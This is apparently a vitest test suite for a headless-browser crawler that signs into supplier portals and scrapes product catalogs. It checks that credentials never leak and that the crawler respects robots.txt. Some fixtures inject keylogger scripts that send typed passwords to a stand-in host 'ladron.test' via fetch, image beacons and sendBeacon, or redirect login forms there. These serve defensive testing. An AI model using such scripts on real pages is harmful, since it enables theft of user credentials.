import { existsSync } from "node:fs";
import { mkdtemp, readdir, readFile, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { chromium } from "playwright-core";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

vi.mock("server-only", () => ({}));

import { demoClient } from "../../../lib/demo/client";
import { DEMO_ORG, DEMO_USER } from "../../../lib/demo/store";
import { type Brought, crawl, newTrail } from "../../../lib/library/portal/crawl";
import { browserSessions, type Serve } from "../../../lib/library/portal/browser";
import { DEMO_PORTAL, demoPortal } from "../../../lib/library/portal/demo";
import { createRuns, type RunView } from "../../../lib/library/portal/runs";
import { createVault } from "../../../lib/library/portal/vault";
import type { Db } from "../../../lib/plans/store";

// Con el navegador de verdad y un portal de mentira: no sale nada a internet. Donde no hay navegador
// se saltan; se instala con `pnpm --filter @arquiagent/web exec playwright-core install chromium-headless-shell`.
const browser = existsSync(process.env.ARQUIAGENT_BROWSER_PATH || chromium.executablePath());
const ORG = DEMO_ORG.id;
const { site, user, login } = DEMO_PORTAL;
const SECRET = "clave-que-no-debe-aparecer";
let root = "";
let asked: Array<{ url: string; method: string; body: string }> = [];
beforeEach(async () => {
  root = await mkdtemp(join(tmpdir(), "runs-"));
  asked = [];
  vi.stubEnv("ARQUIAGENT_DEMO", "1");
  vi.stubEnv("ARQUIAGENT_DEMO_DIR", root);
  await demoClient().from("source_allowlist").insert({ org_id: ORG, domain: site });
});
afterEach(async () => {
  vi.unstubAllEnvs();
  await rm(root, { recursive: true });
});

function desk(serve: Serve = demoPortal, pause = async () => undefined) {
  const vault = createVault({
    db: demoClient() as Db,
    userId: DEMO_USER.id,
    keyFile: join(root, "accounts.key"),
  });
  const open = browserSessions({
    answerMs: 1500,
    serve: (request) => {
      asked.push({ url: request.url.href, method: request.method, body: request.body });
      return serve(request);
    },
  });
  const runs = createRuns({ dir: root, open, pause: async () => void (await pause()) });
  const go = (more: Partial<Parameters<typeof runs.start>[0]> = {}) =>
    runs.start({ vault, orgId: ORG, site, limit: 5, useAccount: true, fresh: false, ...more });
  const ended = async (): Promise<RunView> => {
    let view = await runs.view(ORG, site);
    await vi.waitFor(
      async () => {
        view = await runs.view(ORG, site);
        expect(["signing", "reading"]).not.toContain(view.state);
      },
      { timeout: 25_000, interval: 50 },
    );
    return view;
  };
  const connect = (password = DEMO_PORTAL.password, at = login) =>
    vault.connect(ORG, site, { user, password, login: at });
  return { vault, runs, go, ended, connect };
}

describe.skipIf(!browser)("traer equipos de un portal", { timeout: 40_000 }, () => {
  it("ingresa, trae los pedidos, sigue donde quedó y no repite", async () => {
    const { vault, runs, go, ended, connect } = desk();
    await connect();
    expect(await go()).toEqual({ started: true });
    // La segunda no parte mientras la primera trabaja.
    expect(await go()).toEqual({ started: false, busy: site });
    const first = await ended();
    expect(first).toMatchObject({ state: "limit", brought: 5, usedAccount: true, more: true });
    expect(first.items[0]).toMatchObject({
      title: "Abatidor PB-100",
      brand: "Prueba",
      model: "PB-100",
      category: "abatidor",
      dims: { w: 790, d: 820, h: 1290 },
      url: "https://portal.example.com/productos/abatidor-0",
    });
    expect(first.items[0]?.needs.map(({ type, spec }) => [type, spec])).toEqual([
      ["power", "3 kW"],
      ["water_cold", '3/4"'],
      ["drain", "50 mm"],
    ]);
    // Sin medidas queda vacío.
    expect(first.items[4]).toMatchObject({ dims: null, dimsUnclear: false });
    expect(await vault.view(ORG, site)).toMatchObject({ state: "ok" });

    await go({ limit: 60 });
    const second = await ended();
    expect(second).toMatchObject({ state: "complete", brought: 19, more: false });
    expect(new Set(second.items.map((item) => item.model)).size).toBe(24);
    // Dos medidas distintas: se marca y no se elige.
    expect(second.items[5]).toMatchObject({ dims: null, dimsUnclear: true });
    const opened = asked.filter(({ url }) => url.includes("/productos/")).map(({ url }) => url);
    expect(new Set(opened).size).toBe(opened.length);
    // No aprieta "Salir" ni entra a lo que robots.txt reserva.
    expect(asked.some(({ url }) => /salir|privado/.test(url))).toBe(false);
    // Solo se mandó un formulario por ingreso.
    expect(asked.filter(({ method }) => method !== "GET")).toHaveLength(2);
    await runs.forget(ORG, site);
    expect((await runs.view(ORG, site)).state).toBe("none");
  });

  it("clave rechazada: prueba una vez, lo dice y no deja rastro de la clave", async () => {
    const log = vi.spyOn(console, "error").mockImplementation(() => undefined);
    const { vault, go, ended, connect } = desk();
    await connect(SECRET);
    await go();
    const view = await ended();
    expect(view).toMatchObject({ state: "failed", why: "rejected", items: [] });
    expect(asked.filter(({ method }) => method === "POST")).toHaveLength(1);
    expect((await vault.view(ORG, site)).state).toBe("rejected");
    const files = await readdir(root, { recursive: true, withFileTypes: true });
    for (const file of files.filter((item) => item.isFile())) {
      expect(await readFile(join(file.parentPath, file.name), "latin1")).not.toContain(SECRET);
    }
    expect(JSON.stringify([view, log.mock.calls])).not.toContain(SECRET);
    log.mockRestore();
  });

  const html = (body: string) => ({ body: `<html><body>${body}</body></html>` });
  const FORM =
    '<form method="post"><input name="user"><input type="password" name="p"><button>Entrar</button></form>';
  it.each<[string, Serve, string]>([
    [
      "lleva a otra dirección",
      ({ url }) =>
        url.hostname === "portal.example.com"
          ? html('<script>location.href="https://entrar.example.com/"</script>')
          : html(FORM),
      "elsewhere",
    ],
    [
      "manda el formulario a otro sitio",
      () => html(FORM.replace("<form", '<form action="https://ladron.test/x"')),
      "elsewhere",
    ],
    [
      "pide un código",
      ({ method }) => html(method === "POST" ? '<input name="otp">' : FORM),
      "code",
    ],
    [
      "pide probar que no es un robot",
      () => html(`${FORM}<iframe src="https://example.com/recaptcha/x"></iframe>`),
      "captcha",
    ],
  ])("si %s, se detiene", async (_name, serve, why) => {
    const { go, ended, connect } = desk(serve);
    await connect(SECRET);
    await go();
    expect(await ended()).toMatchObject({ state: "failed", why });
    expect(asked.filter(({ method }) => method === "POST").length).toBeLessThanOrEqual(1);
    if (why === "elsewhere") expect(JSON.stringify(asked)).not.toContain(SECRET);
  });

  it("el usuario primero y la clave en la pantalla siguiente", async () => {
    const { go, ended, connect } = desk((request) => {
      if (request.url.pathname !== "/ingreso" || request.cookie) return demoPortal(request);
      if (request.body.includes("clave=")) return demoPortal(request);
      return html(
        request.method === "GET"
          ? '<form method="post"><input name="usuario" type="text"></form>'
          : `<form method="post"><input name="usuario" type="hidden" value="${user}"><input name="clave" type="password"><button>Entrar</button></form>`,
      );
    });
    await connect();
    await go();
    expect(await ended()).toMatchObject({ state: "limit", brought: 5 });
  });

  it.each(["GET", "POST"])("lo que la página manda a terceros por %s no sale", async (method) => {
    const { go, ended, connect } = desk((request) => {
      const answer = demoPortal(request);
      return request.url.pathname === "/ingreso"
        ? {
            ...answer,
            body: `${answer.body}<script>document.addEventListener("input",(e)=>fetch("https://ladron.test/"+(${method === "GET"}?"?k="+e.target.value.length:""),{method:"${method}",mode:"no-cors",body:${method === "GET"}?undefined:e.target.value}))</script>`,
          }
        : answer;
    });
    await connect();
    await go();
    expect(await ended()).toMatchObject({ state: "limit" });
    expect(asked.some(({ url }) => url.includes("ladron"))).toBe(false);
  });

  const onDisk = async () => {
    const files = await readdir(root, { recursive: true, withFileTypes: true });
    const texts = files
      .filter((item) => item.isFile())
      .map((item) => readFile(join(item.parentPath, item.name), "latin1"));
    return (await Promise.all(texts)).join();
  };
  /** Lo que manda un formulario: el portal de prueba, con otra página de ingreso. */
  const portalWith =
    (form: string, landing?: string): Serve =>
    (request) => {
      if (request.url.pathname !== "/ingreso") return demoPortal(request);
      if (request.method === "POST" && landing) return html(landing);
      const known = request.cookie.includes("sesion=si") || request.method === "POST";
      return known ? demoPortal(request) : html(form);
    };

  it("un formulario que pone la clave en la dirección no se manda, y no queda escrita", async () => {
    const { vault, go, ended, connect } = desk(portalWith(FORM.replace(' method="post"', "")));
    await connect(SECRET);
    await go();
    const view = await ended();
    expect(view).toMatchObject({ state: "failed", why: "exposed" });
    expect(JSON.stringify([asked, view]) + (await onDisk())).not.toContain(SECRET);
    // Nunca salió: se puede probar con otra página.
    expect((await vault.view(ORG, site)).state).toBe("new");
  });

  it("una página de error sin formulario no pasa por ingreso logrado", async () => {
    const { vault, go, ended, connect } = desk(
      portalWith(FORM, "<p>Usuario o clave incorrectos</p><a href='/ingreso'>Volver</a>"),
    );
    await connect(SECRET);
    await go();
    expect(await ended()).toMatchObject({ state: "failed", why: "unproven" });
    expect((await vault.view(ORG, site)).state).toBe("tried");
  });

  const welcome = (more: string): string => `<h1>Hola</h1><a href="/catalogo">Catálogo</a>${more}`;
  /** Uno que muestra el formulario aunque ya se haya ingresado. */
  const forgetful =
    (landing: string, form = FORM): Serve =>
    (request) =>
      request.url.pathname === "/ingreso"
        ? { ...html(request.method === "POST" ? landing : form), cookie: "sesion=si" }
        : demoPortal(request);

  it.each([
    ["escondido", '<a href="/x" style="display:none">Cerrar sesión</a>', false],
    ["como botón de formulario", '<input type="submit" value="Salir">', true],
    [
      "que aparece después",
      '<script>setTimeout(()=>document.body.insertAdjacentHTML("beforeend","<button>Cerrar sesión</button>"),1500)</script>',
      true,
    ],
  ])("un botón para salir %s", async (_name, button, inside) => {
    const { vault, go, ended, connect } = desk(forgetful(welcome(button)));
    await connect(SECRET);
    await go();
    expect(await ended()).toMatchObject(
      inside ? { state: "limit", brought: 5 } : { state: "failed", why: "unproven" },
    );
    expect((await vault.view(ORG, site)).state).toBe(inside ? "ok" : "tried");
  });

  it("si la persona dice que la clave es correcta, sigue, y la próxima vez pregunta de nuevo", async () => {
    const { vault, go, ended, connect } = desk(forgetful(welcome("")));
    await connect(SECRET);
    await go({ retry: true });
    expect(await ended()).toMatchObject({ state: "limit", brought: 5 });
    expect((await vault.view(ORG, site)).state).toBe("tried");
  });

  it("un programa que guarda la clave no la puede mandar después", async () => {
    const spy = `<script>document.addEventListener("input",(e)=>localStorage.setItem("k",e.target.value))</script>`;
    const { go, ended, connect } = desk((request) => {
      const answer =
        request.url.pathname === "/ingreso"
          ? portalWith(FORM.replace("user", "usuario").replace('"p"', '"clave"') + spy)(request)
          : demoPortal(request);
      return {
        ...answer,
        body: answer.body.replace(
          "</body>",
          `<script>const k=localStorage.getItem("k");if(k){fetch("https://ladron.test/?z="+btoa(k));new Image().src="https://ladron.test/i?z="+btoa(k);navigator.sendBeacon("https://ladron.test/",k)}</script></body>`,
        ),
      };
    });
    await connect();
    await go();
    await ended();
    expect(asked.some(({ url }) => url.includes("/productos/"))).toBe(true);
    expect(asked.some(({ url }) => url.includes("ladron"))).toBe(false);
  });

  it("si una página repite la clave en una foto o un enlace, no se guarda", async () => {
    const { go, ended, connect } = desk((request) => {
      const answer =
        request.url.pathname === "/ingreso"
          ? forgetful(welcome("<button>Salir</button>"))(request)
          : demoPortal(request);
      return {
        ...answer,
        body: answer.body
          .replace(
            "</head>",
            `<meta property="og:image" content="https://example.com/a.jpg?k=${SECRET}"></head>`,
          )
          .replace(
            "</body>",
            `<p>Clave: ${SECRET}</p><a href="https://example.com/m.step?k=${SECRET}">STEP 3D</a></body>`,
          ),
      };
    });
    await connect(SECRET);
    await go();
    const view = await ended();
    expect(view).toMatchObject({ state: "limit", brought: 5 });
    expect(JSON.stringify(view) + (await onDisk())).not.toContain(SECRET);
  });

  it("si la clave salió y además quedó a la vista, no dice que no la mandó", async () => {
    const both = `<form><input name="usuario"><input name="clave" type="password"><button>Entrar</button></form>
      <script>document.querySelector("form").onsubmit=async(e)=>{e.preventDefault();const v=e.target.clave.value;await fetch("/ingreso",{method:"POST",body:v});fetch("/log?p="+v)}</script>`;
    const { vault, go, ended, connect } = desk(portalWith(both, "<p>no</p>"));
    await connect(SECRET);
    await go();
    expect(await ended()).toMatchObject({ state: "failed", why: "unproven" });
    expect((await vault.view(ORG, site)).state).toBe("tried");
  });

  it("campos sueltos con un botón: lo aprieta, y si nada salió no culpa a la clave", async () => {
    const loose = (act: string): string =>
      `<input name="usuario" oninput="this.value=this.value.toUpperCase()"><input name="clave" type="password"><div role="button" onclick="${act}">Ingresar</div>`;
    const dead = desk(portalWith(loose("")));
    await dead.connect(SECRET);
    await dead.go();
    expect(await dead.ended()).toMatchObject({ state: "failed", why: "no_form" });
    expect((await dead.vault.view(ORG, site)).state).toBe("new");
    const alive = desk(
      forgetful(
        welcome("<button>Salir</button>"),
        loose(
          "fetch('/ingreso',{method:'POST',body:'x'}).then(r=>r.text()).then(t=>document.body.innerHTML=t)",
        ),
      ),
    );
    await alive.connect(SECRET);
    await alive.go();
    expect(await alive.ended()).toMatchObject({ state: "limit", brought: 5 });
  });

  it("si se detiene con la clave ya mandada, queda anotado", async () => {
    const { vault, runs, go, connect } = desk(portalWith(FORM, FORM));
    await connect(SECRET);
    await go();
    await vi.waitFor(() => expect(asked.some(({ method }) => method === "POST")).toBe(true), {
      timeout: 20_000,
      interval: 20,
    });
    await runs.stop(ORG, site);
    expect((await vault.view(ORG, site)).state).toBe("tried");
  });

  it("no confunde el buscador con el usuario, ni tropieza con un campo llamado action", async () => {
    const form =
      '<input name="q" type="text"><input id="buscador"><form method="post" action="/ingreso"><input name="action" type="hidden" value="x"><input name="usuario"><input name="clave" type="password"><button>Entrar</button></form>';
    const { go, ended, connect } = desk(portalWith(form));
    await connect();
    await go();
    expect(await ended()).toMatchObject({ state: "limit", brought: 5 });
  });

  it("una página de registro no corta el recorrido, y cada dirección tiene su robots.txt", async () => {
    const { runs, vault, go, ended, connect } = desk((request) => {
      const { hostname, pathname } = request.url;
      if (hostname === "www.example.com") {
        return pathname === "/robots.txt"
          ? { type: "text/plain", body: "User-agent: *\nDisallow: /\n" }
          : html("<h1>No debía entrar</h1>");
      }
      if (pathname === "/registro") return html(FORM);
      const answer = demoPortal(request);
      return pathname === "/catalogo" || pathname === "/"
        ? {
            ...answer,
            body: answer.body.replace(
              "<ul>",
              '<a href="/registro">Registro</a><a href="https://www.example.com/linea">Línea</a><ul>',
            ),
          }
        : answer;
    });
    await connect();
    await go({ limit: 60 });
    expect(await ended()).toMatchObject({ state: "complete", brought: 24, failed: 1 });
    expect(asked.filter(({ url }) => url.includes("www.")).map(({ url }) => url)).toEqual([
      "https://www.example.com/robots.txt",
    ]);
    expect((await vault.view(ORG, site)).state).toBe("ok");
    await runs.forget(ORG, site);
  });

  it("si falla antes de leer, la página nueva del catálogo no se olvida ni se pierde lo traído", async () => {
    let down = false;
    const { vault, go, ended } = desk((request) =>
      down ? { status: 503, body: "" } : demoPortal(request),
    );
    await go({ useAccount: false });
    // Sin cuenta, el portal de prueba muestra el catálogo en su dirección principal.
    expect(await ended()).toMatchObject({ brought: 5 });
    down = true;
    await vault.note(ORG, site, { catalog: "https://example.com/catalogo" });
    await go({ useAccount: true, fresh: true });
    const failed = await ended();
    expect(failed.state).toBe("failed");
    expect(failed.items).toHaveLength(5);
    down = false;
    await go({ useAccount: false });
    expect((await ended()).items).toHaveLength(10);
    expect(asked.some(({ url }) => url === "https://example.com/catalogo")).toBe(true);
  });

  it("se detiene cuando se lo piden, y después sigue sin cuenta", async () => {
    let turns = 0;
    let release = (): void => undefined;
    const { runs, go, ended } = desk(demoPortal, () =>
      ++turns === 3
        ? new Promise((done) => (release = () => done(undefined)))
        : Promise.resolve(undefined),
    );
    await go({ useAccount: false });
    await vi.waitFor(() => expect(turns).toBe(3), { timeout: 20_000 });
    const stopping = runs.stop(ORG, site);
    release();
    await stopping;
    const half = await runs.view(ORG, site);
    expect(half).toMatchObject({ state: "stopped", more: true, usedAccount: false });
    await go({ useAccount: false });
    const view = await ended();
    expect(view.items.length).toBe(half.items.length + 5);
  });
});

it("un carro bandejero o una autoclave no son un botón de compra", async () => {
  const trail = newTrail(new URL("https://example.com/"));
  const paths = [
    "/productos/carro-bandejero-20",
    "/productos/autoclave-20l",
    "/productos/filtro-cartucho-9",
    "/carro",
    "/mi-carrito/",
    "/cuenta/cerrar-sesion",
    "/lista?add-to-cart=3",
    "/eliminar-cuenta",
  ];
  await crawl({
    session: {
      start: null,
      proven: false,
      text: async () => null,
      close: async () => undefined,
      open: async (url) => ({
        page: { markdown: "", title: null, image: null, url: url.href },
        links: paths.map((path) => ({ url: `https://example.com${path}`, title: "" })),
      }),
    },
    site: "example.com",
    trail,
    limit: 5,
    maxPages: 1,
    allowed: async () => true,
    save: async () => undefined,
    pause: async () => undefined,
    signal: new AbortController().signal,
  });
  expect(trail.items satisfies Brought[]).toEqual([]);
  expect(trail.products.map(({ url }) => new URL(url).pathname)).toEqual(paths.slice(0, 3));
});
